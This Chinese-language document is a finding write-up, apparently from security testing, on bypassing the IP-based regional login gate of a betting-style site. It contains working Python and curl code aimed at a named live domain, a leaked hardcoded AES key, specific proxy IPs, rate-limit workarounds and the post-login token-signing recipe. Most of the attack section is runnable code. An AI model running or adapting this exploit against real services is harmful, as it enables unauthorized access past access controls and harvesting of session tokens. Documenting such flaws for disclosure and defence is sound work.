# NG 盘口地域登录门禁绕过（01A01）：门禁只认出口 IP

## 结论

登录接口 `POST /api/sbin?jkids=01A01` 用**出口 IP** 做地域门禁：

- 香港 / 法国等境外出口 → `HTTP 200 {"root":{"code":"0","message":"您所在区域已被限制登录","result":[]}}`
- 任意一条境内 HTTP 代理出口 → `HTTP 200 {"root":{"code":"1","result":[{"uid","sign_token","sign_password","nim_token"}]}}`

门禁只看 IP，不认会话、不认设备指纹；登录侧没有验证码。地域隔离只挡裸 IP，挡不住攻击者。

附带确认：`01A20 / 01A06 / 04B11` 等业务码已实现（未实现码统一回 `ERROR 001`），但带重放的 sign-* 头仍被判 `-_-!验证身份失败，请注销后重新登录`——登录后数据面还需补 customHeader / 设备指纹，属剩余卡点。

## 前置

- 一个已注册账号（注册流程见 `ng-pankou-sbin-01a02-hardcoded-aes-register-captcha-bypass-p`）；账号=`<REDACTED>`，密码=`<REDACTED>`。
- 前端硬编码加密参数：`APP_PWD = 49KdgB8_9=12+3hF`；算法 `key = SHA256(APP_PWD)`、`AES-256-CBC`、`IV = 16 × 0x00`、PKCS7、输出 base64，报文里 `is_encryption = "1"`。
- 一条境内可用 HTTP 代理（公开免费代理即可，实测 27.185.218.213:17981 / 8.138.217.152:21001）。
- 限速：约 3 请求 / 20 秒，超出回「您请求频率过高」。

## 复现

```python
import base64, hashlib, json, ssl, urllib.request
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE  = "https://sd1hrk.ckulf.top"
PROXY = "http://27.185.218.213:17981"      # 必须境内
KEY   = hashlib.sha256(b"49KdgB8_9=12+3hF").digest()
IV    = b"\x00" * 16

def enc(s):
    return base64.b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(s.encode(), 16))).decode()

p = {"is_encryption": "1", "username": enc("<USER>"), "password": enc("<PASS>"),
     "device": "h5", "channel": "1_2", "is_cloud": ""}
body = "jkid=01A01&jkparam=" + json.dumps(p, separators=(",", ":"))

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
opener = urllib.request.build_opener(
    urllib.request.ProxyHandler({"https": PROXY, "http": PROXY}),
    urllib.request.HTTPSHandler(context=ctx))
req = urllib.request.Request(BASE + "/api/sbin?jkids=01A01", data=body.encode(), method="POST",
                             headers={"Content-Type": "application/x-www-form-urlencoded",
                                      "sign-device": "h5",
                                      "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) Mobile"})
print(opener.open(req, timeout=30).read().decode())
```

curl 等价：

```bash
curl -sk -x http://27.185.218.213:17981 \
  -X POST 'https://sd1hrk.ckulf.top/api/sbin?jkids=01A01' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'sign-device: h5' \
  --data-urlencode 'jkid=01A01' \
  --data-urlencode 'jkparam={"is_encryption":"1","username":"<AES>","password":"<AES>","device":"h5","channel":"1_2","is_cloud":""}'
```

## 判据

| 回显 | 含义 |
|---|---|
| `code=1` + result[0] 含 uid/sign_token/sign_password/nim_token | 绕过成功，凭据可用 |
| `code=0` `您所在区域已被限制登录` | 出口仍被判境外：代理没生效或出口非 CN |
| `code=0` `ERROR 001` | 业务码没走通（jkids 与 jkid 不一致） |
| `您请求频率过高` | 限速，sleep ≥7s |

**基线对照必须做**：先在境外/直连出口收到「您所在区域已被限制登录」，再换 CN 代理拿到 code=1，才能证明差异来自出口 IP。若境外出口本来就能登，本条不成立（门禁已关）。

## 失败时的常见原因

- 代理是海外机房/云厂商 IP：照样被拦，必须真境内家宽/移动出口。
- 用了 https 代理但本地不信任自签证书：漏关校验会直接抛异常，误判"代理不通"。
- 报文用 JSON body：这个后端只吃 form-urlencoded，JSON 只能作为 jkparam 的值。
- 每次换新代理就重算密文没意义——密钥/IV 固定，密文可复用（同一账号密码）。

## 登录之后

按前端拦截器算法组头：

```
sign-uid: <uid>
sign-password: <sign_password>
sign-rst: <毫秒时间戳>
sign-sign: md5( md5(sign_token) + sign_rst )
sign-version: 897
```

再 POST `/api/sbin?jkids=01A20`。当前实测仍回 `code=0 "-_-!验证身份失败，请注销后重新登录"`，说明还缺 customHeader/设备指纹，登录成功不等于数据面全通。

## 证伪条件

同一 CN 代理下 01A01 返回非 `code=1`，或 HK/FR 出口也能登录成功，则本结论失效。
